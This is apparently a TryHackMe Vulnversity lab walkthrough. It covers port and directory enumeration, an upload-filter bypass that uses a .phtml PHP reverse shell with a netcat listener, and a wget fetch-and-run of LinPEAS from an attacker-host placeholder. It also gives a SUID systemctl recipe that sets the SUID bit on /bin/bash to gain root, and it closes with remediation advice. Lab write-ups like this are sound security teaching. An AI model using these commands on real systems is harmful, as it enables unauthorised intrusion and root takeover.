# Vulnversity — TryHackMe Walkthrough

A walkthrough of the **Vulnversity** room on TryHackMe, covering network reconnaissance, web directory enumeration, file-upload validation testing, and Linux privilege escalation. The web application restricts PHP uploads, but the report identifies `.phtml` as an accepted extension. Renaming a PHP reverse-shell payload to use that extension allows it to be uploaded and executed from the `/internal/uploads/` directory, providing an initial shell as `www-data`.

After obtaining access, the user flag is retrieved from the `bill` account's home directory. Local enumeration with LinPEAS identifies an exploitable SUID `systemctl` binary. The report adapts the GTFOBins systemctl technique: a temporary systemd service is created whose command changes `/bin/bash` to an SUID executable. Running Bash with `-p` then provides a privileged shell.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Test only systems you own or have explicit permission to assess. Target addresses, callback addresses, usernames, and flags are lab-specific. Do not reuse lab payloads against third-party systems.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Vulnversity |
| Difficulty | Easy |
| Operating System | Linux (Ubuntu, based on the web-server evidence) |
| Machine Type | Boot2Root |
| Primary Services | FTP (21), SSH (22), SMB (139/445), HTTP (3333) |
| Web Server | Apache 2.4.18 (Ubuntu) |
| Initial Weakness | File-upload extension validation bypass |
| Initial Access | PHP reverse shell uploaded as `.phtml` |
| Initial User | `www-data` |
| User Account | `bill` |
| Privilege Escalation | SUID `systemctl` |
| Reference | GTFOBins — systemctl |
| Final Access | Root |

## Scope

The assessment covers the target's exposed network services, HTTP directory enumeration, the `/internal/` upload form, server-side file-extension validation, and the publicly accessible `/internal/uploads/` directory. Post-exploitation enumeration focuses on locating the user flag, transferring and running LinPEAS, identifying SUID binaries, and validating the privilege-escalation path through `systemctl`.

## Objectives

- Enumerate exposed ports and identify service versions.
- Discover web directories using Gobuster.
- Enumerate the `/internal/` path separately.
- Inspect the file-upload form and its PHP extension restrictions.
- Identify `.phtml` as an accepted upload extension.
- Upload a PHP reverse shell using the accepted extension.
- Start a Netcat listener and trigger the uploaded file.
- Confirm the initial shell context as `www-data`.
- Upgrade the shell to an interactive TTY.
- Locate and retrieve `user.txt` from the `bill` home directory.
- Transfer and execute LinPEAS.
- Identify the SUID-enabled `systemctl` binary.
- Use the GTFOBins systemctl technique to create an SUID Bash binary.
- Obtain root access and retrieve `root.txt`.

## Skills & Tools

`Nmap` · `Gobuster` · `HTTP Enumeration` · `File Upload Testing` · `Extension Filter Bypass` · `PHP` · `Netcat` · `Reverse Shell` · `TTY Upgrade` · `Python HTTP Server` · `LinPEAS` · `Linux SUID` · `systemctl` · `GTFOBins` · `Linux Privilege Escalation`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Gobuster directory enumeration
        |
        v
Discover /internal/ upload form
        |
        v
Test PHP extension restrictions
        |
        v
Identify .phtml as an accepted extension
        |
        v
Upload PHP reverse shell as shell.phtml
        |
        v
Start Netcat listener and trigger uploaded file
        |
        v
Reverse shell as www-data
        |
        v
Upgrade shell and retrieve bill's user.txt
        |
        v
Transfer and run LinPEAS
        |
        v
Discover SUID systemctl
        |
        v
Create temporary systemd service
        |
        v
Service changes /bin/bash to SUID
        |
        v
Execute /bin/bash -p
        |
        v
Root shell and root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service-version detection:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

The report identifies multiple exposed services. The HTTP service is running on port `3333`, with Apache `2.4.18` on Ubuntu. This non-standard HTTP port is the primary web application entry point for the assessment.

Review all discovered services rather than assuming that HTTP is running on port `80`.

![Vulnversity walkthrough evidence 01](assets/vulnversity-stage-01.png)

### 2. Web Directory Enumeration

Enumerate the web application on port `3333` with Gobuster:

```bash
gobuster dir -u http://<TARGET_IP>:3333/ \
  -w <WORDLIST_PATH>
```

The initial scan identifies several paths, including `/internal/`. The report then performs a second directory scan against this path to enumerate its contents in more detail.

![Vulnversity walkthrough evidence 02](assets/vulnversity-stage-02.png)

### 3. Enumerate the `/internal/` Directory

Run Gobuster against the discovered internal path:

```bash
gobuster dir -u http://<TARGET_IP>:3333/internal/ \
  -w <WORDLIST_PATH>
```

The report confirms that `/internal/` contains the upload functionality. This becomes the main focus for initial access.

![Vulnversity walkthrough evidence 03](assets/vulnversity-stage-03.png)

### 4. Initial Access — Inspect the File-Upload Form

Open the upload page under `/internal/` and inspect the accepted file types. The application blocks standard PHP uploads, so a normal `.php` reverse-shell file is not accepted.

The report tests alternative PHP-related extensions and identifies `.phtml` as an extension accepted by the application. This indicates that the server-side validation relies on an incomplete extension restriction.

![Vulnversity walkthrough evidence 04](assets/vulnversity-stage-04.png)

### 5. Prepare and Upload the PHP Reverse Shell

Use a standard PHP reverse-shell payload and change its filename extension to `.phtml`. Configure the payload with the attacker's reachable TryHackMe VPN address and the callback port used by the listener.

For example, the uploaded filename is:

```text
shell.phtml
```

Upload the renamed payload through the `/internal/` form. The report shows the upload completing successfully.

Only use a callback address reachable from the lab target; do not copy an address from a screenshot or reuse it outside the lab.

![Vulnversity walkthrough evidence 05](assets/vulnversity-stage-05.png)

### 6. Start the Netcat Listener

Start a listener on the attacking machine using the same port configured in the PHP payload:

```bash
nc -nvlp 1234
```

Keep the listener running while triggering the uploaded file.

![Vulnversity walkthrough evidence 06](assets/vulnversity-stage-06.png)

### 7. Trigger the Uploaded Shell

Browse to the uploaded file in the web-accessible upload directory:

```text
http://<TARGET_IP>:3333/internal/uploads/shell.phtml
```

When the server executes the uploaded PHP payload, the listener should receive a connection. The report confirms that the uploaded file is present in the `/internal/uploads/` directory.

Verify the initial shell:

```bash
whoami
id
```

The initial context is the Apache web-server account, `www-data`.



### 8. Upgrade the Shell and Retrieve the User Flag

The initial reverse shell is limited. The report attempts to upgrade it to a more interactive Bash session using Python's `pty` module:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```

Then enumerate the home directories and locate the `bill` account:

```bash
cd /home
ls -la
cd /home/bill
ls -la
cat user.txt
```
![Vulnversity walkthrough evidence 07](assets/vulnversity-stage-07.png)
The report confirms that the user flag is located in `/home/bill/user.txt`. The flag value is intentionally omitted from this public write-up.



### 9. Transfer LinPEAS to the Target

The report transfers `linpeas.sh` to the compromised machine using a temporary HTTP server on the attacking machine.

On the attacking machine, from the directory containing LinPEAS:

```bash
python3 -m http.server 8000
```

From the target shell:

```bash
cd /tmp
wget http://<ATTACKER_IP>:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```
![Vulnversity walkthrough evidence 08](assets/vulnversity-stage-08.png)
Use the attacker's reachable lab VPN address in place of `<ATTACKER_IP>`. The original report shows a failed transfer attempt followed by a successful download; verify the HTTP server is reachable and the URL is correct if the first attempt fails.

![Vulnversity walkthrough evidence 09](assets/vulnversity-stage-09.png)

### 10. Identify the SUID `systemctl` Binary

Review the LinPEAS output for SUID-enabled binaries. The report identifies `systemctl` as an interesting SUID finding and follows the corresponding GTFOBins technique.

SUID programs run with the effective user ID of the file owner. If a powerful system-management utility is unnecessarily configured with the SUID bit, it may allow a local user to execute actions with elevated privileges.

![Vulnversity walkthrough evidence 10](assets/vulnversity-stage-10.png)

### 11. Privilege Escalation — SUID `systemctl`

The report adapts the GTFOBins systemctl technique. It creates a temporary systemd service whose `ExecStart` command changes the permissions on `/bin/bash` to set the SUID bit.

The service definition shown in the report follows this structure:

```ini
[Service]
Type=oneshot
ExecStart=/bin/sh -c 'chmod +s /bin/bash'
[Install]
WantedBy=multi-user.target
```

The report initially tries the GTFOBins example command that writes command output to `/tmp/output`, but that approach does not work in the target environment. It is modified to run `chmod +s /bin/bash` instead.

The corresponding service setup and enablement commands are shown in the original evidence:

```bash
TF=$(mktemp).service
# Create the service file using the definition above.
./systemctl link "$TF"
./systemctl enable --now "$TF"
```

The important result is that the service executes the permission change with elevated privileges. The original screenshot documents the service creation and execution.

![Vulnversity walkthrough evidence 11](assets/vulnversity-stage-11.png)

### 12. Obtain Root Access and Retrieve the Root Flag

After the service has run, execute Bash in privileged mode:

```bash
/bin/bash -p
```

Verify the resulting identity:

```bash
whoami
id
```

Then retrieve the root flag:

```bash
cat /root/root.txt
```

The final screenshot confirms root access and shows the root flag being read. The flag value is intentionally omitted from this public write-up.

![Vulnversity walkthrough evidence 12](assets/vulnversity-stage-12.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| File-upload extension validation can be bypassed using `.phtml` | High | Allows a PHP payload to pass the application's upload restriction |
| Uploaded PHP content is reachable and executable | Critical | Enables remote code execution and initial access as `www-data` |
| SUID-enabled `systemctl` binary | Critical | Provides a path to privileged service execution |
| Privileged service changes `/bin/bash` permissions | Critical | Creates an SUID Bash binary that can be used to obtain root |

## Remediation Recommendations

- Use a strict allowlist of permitted upload formats and validate file content with a trusted parser; do not rely only on filename extensions.
- Reject executable and server-side script formats, including alternative PHP extensions such as `.phtml`.
- Store uploaded files outside the web root wherever possible.
- Disable PHP and other server-side script execution in upload directories.
- Run the web application with a dedicated low-privilege account and restrict its filesystem permissions.
- Audit SUID binaries regularly and remove the SUID bit from `systemctl` and other utilities that do not require it.
- Restrict access to service-management tools and prevent unprivileged users from creating or enabling privileged systemd services.
- Ensure systemd service files and their parent directories are writable only by trusted administrators.
- Monitor changes to SUID permissions, particularly changes to common shells such as `/bin/bash`.
- Keep the operating system and web-server packages patched.
- Monitor web-server processes for unexpected child processes and outbound connections.

## References

- [TryHackMe — Vulnversity](https://tryhackme.com/room/vulnversity)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [LinPEAS](https://github.com/peass-ng/PEASS-ng)
- [GTFOBins — systemctl](https://gtfobins.github.io/gtfobins/systemctl/)
- [systemd Documentation](https://www.freedesktop.org/software/systemd/man/latest/systemd.service.html)
- [Apache HTTP Server Documentation](https://httpd.apache.org/docs/)

---

*All 12 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX order: Nmap scan, initial Gobuster results, `/internal/` directory enumeration, upload form, successful `.phtml` upload, Netcat listener, uploaded shell in `/internal/uploads/`, initial shell and user flag, LinPEAS transfer attempt/output, SUID discovery, systemctl service configuration, and final root shell/root flag. Commands are copyable; target and callback addresses use placeholders, and recovered flags are omitted.*
